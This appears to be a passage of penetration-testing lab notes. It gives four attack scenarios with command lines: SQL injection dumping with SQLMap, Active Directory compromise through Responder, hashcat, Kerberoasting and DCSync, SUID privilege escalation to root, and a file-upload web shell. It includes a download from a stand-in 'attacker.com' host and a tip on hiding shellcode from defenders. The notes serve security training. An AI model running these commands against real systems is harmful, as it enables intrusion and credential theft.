## Example Scenarios

### Example 1: Initial Foothold via Web Application

**Objective**: Gain initial access through a vulnerable web application

**Steps**:
1. Reconnaissance with Nmap and Nikto
2. Identified SQL injection vulnerability
3. Used SQLMap to dump database credentials
4. SSH access with recovered credentials

**Commands**:
```bash
# 1. Initial scan
nmap -sV -sC -p- 192.168.1.10 -oA initial_scan

# 2. Web vulnerability scan
nikto -h http://192.168.1.10

# 3. SQL injection exploitation
sqlmap -u "http://192.168.1.10/login.php?id=1" --dbs
sqlmap -u "http://192.168.1.10/login.php?id=1" -D webapp --tables
sqlmap -u "http://192.168.1.10/login.php?id=1" -D webapp -T users --dump

# 4. SSH with recovered credentials
ssh user@192.168.1.10
```

**Lessons Learned**:
- Always enumerate web applications thoroughly
- SQLMap automation saves time but manual testing reveals more
- Credential reuse is common in corporate environments

---

### Example 2: Active Directory Enumeration & Exploitation

**Objective**: Compromise Active Directory environment

**Steps**:
1. Initial LLMNR/NBT-NS poisoning with Responder
2. Crack captured NTLMv2 hashes
3. Enumerate AD with BloodHound
4. Kerberoasting attack to get service account credentials
5. DCSync to dump domain credentials

**Commands**:
```bash
# 1. LLMNR poisoning
sudo responder -I eth0 -wrf

# 2. Crack hashes with Hashcat
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 3. BloodHound enumeration
bloodhound-python -u user -p password -d domain.local -dc dc.domain.local -c All

# 4. Kerberoasting
GetUserSPNs.py domain.local/user:password -dc-ip 192.168.1.5 -request

# 5. DCSync attack
secretsdump.py domain.local/Administrator:password@192.168.1.5
```

**Lessons Learned**:
- LLMNR/NBT-NS poisoning is effective in enterprise environments
- Choose stageless payloads to hide the shellcodes from blue teams
- BloodHound reveals attack paths that manual enumeration might miss
- Kerberoasting targets often have weak passwords
- Always perform complete credential dumping once Domain Admin access is achieved

---

### Example 3: Privilege Escalation on Linux

**Objective**: Escalate from low-privilege user to root

**Steps**:
1. Upload and run LinPEAS
2. Identified SUID binary with insecure permissions
3. Exploited SUID binary to get root shell

**Commands**:
```bash
# 1. Upload LinPEAS
wget http://attacker.com/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_output.txt

# 2. Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# 3. Check vulnerable SUID binary (example: /usr/bin/find)
# GTFOBins search for the binary
/usr/bin/find . -exec /bin/sh -p \; -quit

# Alternative SUID exploitation
/usr/bin/nmap --interactive
nmap> !sh
```

**Lessons Learned**:
- LinPEAS automates privilege escalation enumeration
- GTFOBins is invaluable for SUID/sudo exploitation
- Always check file permissions and capabilities
- Kernel exploits should be last resort

---

### Example 4: Web Application Testing (OWASP Top 10)

**Objective**: Identify and exploit common web vulnerabilities

**Steps**:
1. Directory enumeration with Gobuster
2. Identified upload functionality
3. Bypassed file upload restrictions
4. Uploaded web shell for RCE

**Commands**:
```bash
# 1. Directory enumeration
gobuster dir -u http://192.168.1.10 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html

# 2. Fuzzing parameters
ffuf -u http://192.168.1.10/page.php?FUZZ=test -w parameters.txt

# 3. File upload with Burp Suite
# Intercept upload request
# Modify Content-Type and file extension
# shell.php.jpg -> shell.php with image/jpeg MIME type

# 4. Access webshell
curl http://192.168.1.10/uploads/shell.php?cmd=id
```

**Lessons Learned**:
- Content-Type validation alone is insufficient
- Always test file upload functionality
- Use Burp Suite for request manipulation
- Web shells provide easy persistence